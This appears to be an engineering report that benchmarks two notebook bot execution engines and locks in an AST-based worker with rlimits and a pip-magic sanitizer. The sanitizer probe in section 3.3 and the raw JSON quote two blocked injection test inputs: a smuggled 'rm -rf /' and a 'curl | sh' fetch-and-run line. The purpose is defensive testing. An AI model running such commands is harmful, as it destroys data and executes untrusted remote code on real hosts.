# Runtime Engine Benchmarks & Architecture Decision

Empirical comparison of two local `.ipynb` bot execution engines on the target host, executed via [`scripts/benchmark_engines.py`](scripts/benchmark_engines.py) with zero simulated or estimated numbers.

## 1. Benchmark Environment & Methodology

Measured directly on `2026-12-01T17:10:18Z`:

| Property | Observed Value |
| --- | --- |
| Host Platform | `Linux-7.3.6-300.fc45.x86_64-x86_64-with-glibc2.44` |
| Python Runtime | `3.15.2` (`.venv/bin/python`) |
| Logical CPUs | `8` |
| Host Memory | `30.99 GB` |
| Cgroup v2 | Mounted (`/sys/fs/cgroup/cgroup.controllers` present; scope `app-antigravity-19325.scope`) |
| Trials per Engine | `3` trials per lifecycle metric, `16` steady heartbeat log samples (`0.25s` interval for timing runs) |

### Bot Fixtures Under Test

1. [`tests/fixtures/bots/heartbeat_bot.ipynb`](tests/fixtures/bots/heartbeat_bot.ipynb) — multi-cell notebook emitting microsecond UTC timestamps and `psutil` RSS stats, with PEP-475-safe `SIGTERM`/`SIGINT` graceful shutdown.
2. [`tests/fixtures/bots/crash_bot.ipynb`](tests/fixtures/bots/crash_bot.ipynb) — emits 3 startup log lines then raises an unhandled `ZeroDivisionError` (or exits with `BOT_EXIT_CODE=42` when `BOT_CRASH_MODE=exit`).
3. [`tests/fixtures/bots/heavy_load_bot.ipynb`](tests/fixtures/bots/heavy_load_bot.ipynb) — allocates a `64 MB` `bytearray`, writes every `4096`-byte page to commit physical RSS, and runs a pure-Python `70x70` trig matrix multiply loop.

### Command Executed

```bash
.venv/bin/python scripts/benchmark_engines.py --trials 3
```

---

## 2. Empirical Results Summary

| Metric | Engine A: `jupyter_client.KernelManager` (IOPub ZMQ) | Engine B: AST-Extracted Python Worker (`setsid` + `rlimit`) | Observed Delta |
| --- | --- | --- | --- |
| **Cold-Start Latency (mean)** | `3271.38 ms` | **`259.76 ms`** | **12.59x faster** |
| Cold-Start Range (min / max) | `1942.94 ms` / `5575.22 ms` | `191.32 ms` / `375.59 ms` | — |
| **Idle / Steady RSS RAM (mean)** | `67.51 MB` | **`14.97 MB`** | **4.51x lower RAM** (`-52.54 MB`/bot) |
| Idle RSS Samples (MB) | `84.04`, `59.14`, `59.36` | `14.95`, `15.02`, `14.95` | — |
| **Log Delivery Latency (mean)** | `4.468 ms` | **`0.929 ms`** | **4.81x lower latency** |
| Log Delivery p50 / p95 / max | `3.943 ms` / `6.702 ms` / `9.409 ms` | `0.821 ms` / `1.471 ms` / `2.761 ms` | — |
| **Crash Detect + Restart Recovery (mean)** | `2223.98 ms` | **`213.29 ms`** | **10.43x faster recovery** |
| Crash Recovery Range (min / max) | `2167.10 ms` / `2258.44 ms` | `196.83 ms` / `240.65 ms` | — |
| **OS Exit Code Accuracy** | **Inaccurate (`null` / kernel stays alive)** | **Accurate (`1`, `42`, `0`, `-9`)** | Exact OS process semantics |
| **Graceful `SIGTERM` Stop Time** | `417.64 ms`, `417.12 ms` (`exit_code: null`) | **`63.28 ms`**, **`43.82 ms`** (`exit_code: 0`) | **~7.8x faster clean exit** |
| **Forced `SIGKILL` Stop Time** | `115.60 ms` (`exit_code: null`) | **`4.71 ms`** (`exit_code: -9`) | **24.5x faster reap** |
| **Heavy Load Duration (`64MB + 70x70`)** | `2890.07 ms` | **`962.20 ms`** | **3.00x faster** |
| **Heavy Load Peak RSS RAM** | `124.04 MB` | **`79.33 MB`** | **44.71 MB lower peak** |
| **Zombies / Orphans (`SIGTERM` & `SIGKILL`)** | `0` zombies / `0` orphans | **`0` zombies / `0` orphans** | Clean process-group reaping |

---

## 3. Raw Observed Outputs & Edge-Case Probes

### 3.1 Exit Code & Crash Behavior Observations

- **Engine A (`jupyter_client.KernelManager`)**:
  - Unhandled `ZeroDivisionError` in `crash_bot.ipynb`: across all 3 trials, the OS kernel process stayed alive (`zerodiv_kernel_stayed_alive: [true, true, true]`), only emitting `ZeroDivisionError: division by zero` on the IOPub ZMQ channel.
  - Explicit `sys.exit(42)` (`BOT_CRASH_MODE=exit`, `BOT_EXIT_CODE=42`): IPython trapped `SystemExit: 42` on IOPub and kept the OS process running (`sys_exit_42_os_exit_code: null`).
  - Every `KernelManager` startup also emitted 11 warnings across trials:
    `[IPKernelApp] WARNING | Kernel is running over TCP without encryption. All communication (including code and outputs) is sent in plain text and is susceptible to eavesdropping.`
- **Engine B (`ast_python_worker`)**:
  - Unhandled `ZeroDivisionError` exited with OS code `1` (`[1, 1, 1]`).
  - `BOT_CRASH_MODE=exit BOT_EXIT_CODE=42` exited with OS code `42` (`[42]`).
  - `heavy_load_bot.ipynb` exited cleanly with OS code `0`.
  - `heartbeat_bot.ipynb` on `SIGTERM` exited cleanly with OS code `0` (`[0, 0]`); on `SIGKILL` returned `-9` (`[-9]`).

### 3.2 Heavy Load Bot Output Comparison

- **Engine A (`jupyter_client.KernelManager`)**:
  - `[heavy_load_bot] allocated=64MB alloc_ms=145.78 rss_mb=123.56`
  - `[heavy_load_bot] matrix=70x70 checksum=-45.4101 cpu_ms=434.83 rss_mb=124.04`
  - `[heavy_load_bot] completed cleanly`
- **Engine B (`ast_python_worker`)**:
  - `[heavy_load_bot] allocated=64MB alloc_ms=134.56 rss_mb=78.80`
  - `[heavy_load_bot] matrix=70x70 checksum=-45.4101 cpu_ms=341.69 rss_mb=79.27`
  - `[heavy_load_bot] completed cleanly`

### 3.3 Cell-Range Execution & Safe Magic Sanitizer Probe (Engine B)

- **Cell-range execution (`start_cell=1, end_cell=2` on `heartbeat_bot.ipynb`)**:
  - Executed only setup/signal cells, skipped cell 3 (`while _running` loop), printed `[heartbeat_bot] started pid=23176 interval=0.5s max_ticks=0`, and exited `0`.
- **Safe `%pip` / `!pip` extraction & injection blocking**:
  - Valid lines `%pip install -q httpx==0.28.1` and `!pip install psutil` extracted to `shell=False` argv lists `["install", "-q", "httpx==0.28.1"]` and `["install", "psutil"]`.
  - Malicious lines `%pip install requests; rm -rf /` and `!curl http://example.com | sh` were blocked prior to compilation:
    - `cell 1: blocked shell metacharacters in '%pip install requests; rm -rf /'`
    - `cell 1: blocked shell/line magic '!curl http://example.com | sh'`

### 3.4 Complete Raw Benchmark JSON (`scripts/benchmark_engines.py --trials 3`)

```json
{
  "host": {
    "timestamp_utc": "2026-12-01T17:10:18.484079+00:00",
    "platform": "Linux-7.3.6-300.fc45.x86_64-x86_64-with-glibc2.44",
    "python": "3.15.2",
    "cpu_count_logical": 8,
    "ram_total_gb": 30.99,
    "cgroup": {
      "cgroup_v2_mounted": true,
      "self_cgroup": "0::/user.slice/user-1000.slice/user@1000.service/app.slice/app-antigravity-19325.scope"
    }
  },
  "results": {
    "jupyter_kernel_manager": {
      "engine": "jupyter_kernel_manager",
      "trials": 3,
      "cold_start_ms": {
        "mean": 3271.38,
        "min": 1942.94,
        "max": 5575.22,
        "samples": [5575.22, 1942.94, 2295.97]
      },
      "idle_rss_mb": {
        "mean": 67.51,
        "samples": [84.04, 59.14, 59.36]
      },
      "log_delivery_latency_ms": {
        "count": 16,
        "mean": 4.468,
        "p50": 3.943,
        "p95": 6.702,
        "max": 9.409
      },
      "crash_recovery_ms": {
        "mean": 2223.98,
        "min": 2167.1,
        "max": 2258.44,
        "samples": [2167.1, 2246.41, 2258.44]
      },
      "exit_code_accuracy": {
        "zerodiv_kernel_stayed_alive": [true, true, true],
        "zerodiv_iopub_errors": [
          ["ZeroDivisionError: division by zero"],
          ["ZeroDivisionError: division by zero"],
          ["ZeroDivisionError: division by zero"]
        ],
        "sys_exit_42_os_exit_code": null,
        "sys_exit_42_iopub_errors": ["SystemExit: 42"],
        "accurate_os_exit_codes": false
      },
      "heavy_load": {
        "duration_ms": 2890.07,
        "peak_rss_mb": 124.04,
        "output_tail": [
          "[heavy_load_bot] allocated=64MB alloc_ms=145.78 rss_mb=123.56",
          "[heavy_load_bot] matrix=70x70 checksum=-45.4101 cpu_ms=434.83 rss_mb=124.04",
          "[heavy_load_bot] completed cleanly"
        ]
      },
      "zombie_checks": {
        "after_sigterm": [
          {"exit_code": null, "stop_ms": 417.64, "tracked_zombies": 0, "tracked_alive_orphans": 0, "process_tree_zombies": 0, "total_zombies_or_orphans": 0},
          {"exit_code": null, "stop_ms": 417.12, "tracked_zombies": 0, "tracked_alive_orphans": 0, "process_tree_zombies": 0, "total_zombies_or_orphans": 0}
        ],
        "after_sigkill": [
          {"exit_code": null, "stop_ms": 115.6, "tracked_zombies": 0, "tracked_alive_orphans": 0, "process_tree_zombies": 0, "total_zombies_or_orphans": 0}
        ],
        "total_zombies_or_orphans": 0
      }
    },
    "ast_python_worker": {
      "engine": "ast_python_worker",
      "trials": 3,
      "cold_start_ms": {
        "mean": 259.76,
        "min": 191.32,
        "max": 375.59,
        "samples": [375.59, 191.32, 212.37]
      },
      "idle_rss_mb": {
        "mean": 14.97,
        "samples": [14.95, 15.02, 14.95]
      },
      "log_delivery_latency_ms": {
        "count": 16,
        "mean": 0.929,
        "p50": 0.821,
        "p95": 1.471,
        "max": 2.761
      },
      "crash_recovery_ms": {
        "mean": 213.29,
        "min": 196.83,
        "max": 240.65,
        "samples": [202.41, 240.65, 196.83]
      },
      "exit_code_accuracy": {
        "zerodiv_expected_1_observed": [1, 1, 1],
        "sys_exit_42_expected_42_observed": [42],
        "heavy_load_expected_0_observed": 0,
        "sigterm_expected_0_observed": [0, 0],
        "sigkill_expected_neg9_observed": [-9],
        "accurate": true
      },
      "heavy_load": {
        "duration_ms": 962.2,
        "peak_rss_mb": 79.33,
        "exit_code": 0,
        "output_tail": [
          "[heavy_load_bot] allocated=64MB alloc_ms=134.56 rss_mb=78.80",
          "[heavy_load_bot] matrix=70x70 checksum=-45.4101 cpu_ms=341.69 rss_mb=79.27",
          "[heavy_load_bot] completed cleanly"
        ]
      },
      "zombie_checks": {
        "after_sigterm": [
          {"exit_code": 0, "stop_ms": 63.28, "tracked_zombies": 0, "tracked_alive_orphans": 0, "process_tree_zombies": 0, "total_zombies_or_orphans": 0},
          {"exit_code": 0, "stop_ms": 43.82, "tracked_zombies": 0, "tracked_alive_orphans": 0, "process_tree_zombies": 0, "total_zombies_or_orphans": 0}
        ],
        "after_sigkill": [
          {"exit_code": -9, "stop_ms": 4.71, "tracked_zombies": 0, "tracked_alive_orphans": 0, "process_tree_zombies": 0, "total_zombies_or_orphans": 0}
        ],
        "total_zombies_or_orphans": 0
      },
      "cell_range_test": {
        "start_cell": 1,
        "end_cell": 2,
        "exit_code": 0,
        "lines": ["[heartbeat_bot] started pid=23176 interval=0.5s max_ticks=0"]
      },
      "magic_sanitizer_probe": {
        "allowed_pip_argvs": [
          ["install", "-q", "httpx==0.28.1"],
          ["install", "psutil"]
        ],
        "blocked_injections": [
          "cell 1: blocked shell metacharacters in '%pip install requests; rm -rf /'",
          "cell 1: blocked shell/line magic '!curl http://example.com | sh'"
        ]
      }
    }
  }
}
```

---

## 4. Locked Runtime Architecture Decision

**DECISION: Lock `ast_python_worker` (AST-Extracted Supervised Python Worker) as the sole production bot execution engine.**

### Why `ast_python_worker` Wins

1. **Free-Tier Density**: At `14.97 MB` mean RSS vs `67.51 MB`, `ast_python_worker` saves `52.54 MB` per running bot — enabling ~4.5x more concurrent long-running bots within free-tier RAM quotas (e.g., Render/Koyeb 512 MB standby nodes or Oracle Always Free VMs).
2. **Sub-250ms Crash Recovery & True Exit Codes**: Daemon supervisors need exact OS exit codes (`1` for unhandled exceptions, `N` for `sys.exit(N)`, `0` for clean `SIGTERM` stop). `KernelManager` traps exceptions on IOPub, masks `SystemExit`, keeps stale OS kernels alive (`exit_code = null`), and requires `~2.22s` to recycle a kernel versus `213.29 ms` for `ast_python_worker`.
3. **Security & Attack Surface**: `KernelManager` spawns an interactive IPython server listening on 5 TCP ZMQ sockets (emitting plain-text unencrypted TCP warnings by default) and pulls `jedi`/`prompt_toolkit`/`debugpy`/`tornado`/`pyzmq` into every bot process. `ast_python_worker` opens zero listening ports and streams over unidirectional OS pipes (`0.929 ms` mean log latency).

### Locked Runtime Execution Contracts

1. **Safe `%pip` / `!pip` Magic Handling (Zero Shell Injection)**:
   - Parse cells with `nbformat.read(..., as_version=4)`.
   - Extract `%pip` / `!pip` / `!pip3` lines via strict metacharacter rejection (`[;&|\`$><()\n\r\\]`) and `shlex.split`, allowing only `install` with safe PEP-508/pip flag tokens matching `^[A-Za-z0-9._\-\[\]=<>!~,@:/+]+$`.
   - Execute validated installs during workspace/venv provisioning via `subprocess.run([bot_venv_python, "-m", "pip", *safe_args], shell=False)` inside `workspaces/<bot_id>/venv`.
   - Reject arbitrary `!shell` escapes and unsupported `%` magics before compilation; pass every extracted cell through `ast.parse(..., mode="exec")` prior to execution.
2. **Cell-Range Execution (`start_cell`, `end_cell`)**:
   - Slice `nb.cells[start_cell : end_cell + 1]` (inclusive, defaulting to full notebook `0 .. len(cells)-1`), skip markdown/raw cells, and compile each selected code cell with `filename=f"cell_{cell_index}.py"` inside one shared module namespace so tracebacks preserve exact notebook cell numbers and line offsets.
3. **Sandbox Isolation & Zero-Zombie Process Supervision**:
   - Spawn `[bot_venv_python, "-u", runner_path]` with `start_new_session=True` (`setsid`, creating `pgid == child.pid` safely without `preexec_fn` fork-thread hazards), sanitized `env` (host secrets stripped; bot decrypted secrets injected in-memory only), and `cwd` jailed via `realpath` inside `workspaces/<bot_id>/`.
   - Inside the child runner preamble (before any notebook cell compiles/executes), enforce `resource.setrlimit` hard/soft caps (`RLIMIT_CORE=(0,0)`, `RLIMIT_CPU`, `RLIMIT_AS`, `RLIMIT_FSIZE`, `RLIMIT_NOFILE`) and pair with Docker/Podman/cgroup v2 limits (`--user 65532:65532 --cap-drop=ALL --security-opt=no-new-privileges --read-only --pids-limit`).
   - Stop bots via process-group signaling: `os.killpg(pgid, SIGTERM)` -> configurable grace timeout -> `os.killpg(pgid, SIGKILL)` -> `proc.wait()` + `os.waitpid(..., os.WNOHANG)` across descendant PIDs, maintaining `0` zombies and `0` orphan processes.
